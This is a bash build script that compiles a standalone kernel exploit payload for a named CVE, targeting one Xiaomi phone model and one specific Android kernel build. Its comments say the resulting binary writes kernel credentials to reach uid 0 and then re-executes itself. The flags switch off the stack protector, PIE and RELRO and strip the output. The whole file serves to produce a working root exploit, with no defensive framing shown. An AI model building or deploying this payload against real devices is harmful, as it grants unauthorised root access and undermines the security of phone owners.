#!/bin/bash
# Build the standalone CVE-2026-98260 payload for Xiaomi 18 / venice.
#
# Target kernel:
# 6.18.21-android17-5-g805aa6adea19-abogki576585092-4k
#
# Source provenance is recorded in cve-2026-98260-uid0.c.
set -euo pipefail
here="$(cd "$(dirname "$0")" && pwd)"
out_dir="$here/build"
ndk="${ANDROID_NDK_HOME:?Set ANDROID_NDK_HOME to an installed Android NDK}"
prebuilt=linux-x86_64
api=35
cc="$ndk/toolchains/llvm/prebuilt/$prebuilt/bin/aarch64-linux-android$api-clang"
mkdir -p "$out_dir"

# The payload re-execs itself through /proc/self/exe after the cred write, so
# it must be a static, non-PIE binary that can stay on the pushed path.
# Flags are the ones the upstream (zjns) build uses, kept verbatim.
"$cc" -O2 -std=gnu11 -static \
  -fno-stack-protector -fno-pic -I"$here" \
  -ffunction-sections -fdata-sections \
  "$here/cve-2026-98260-uid0.c" -o "$out_dir/cve-2026-98260-uid0" \
  -Wl,--gc-sections -Wl,-s -Wl,--build-id=none \
  -Wl,-z,norelro -pthread

sha256sum "$out_dir/cve-2026-98260-uid0"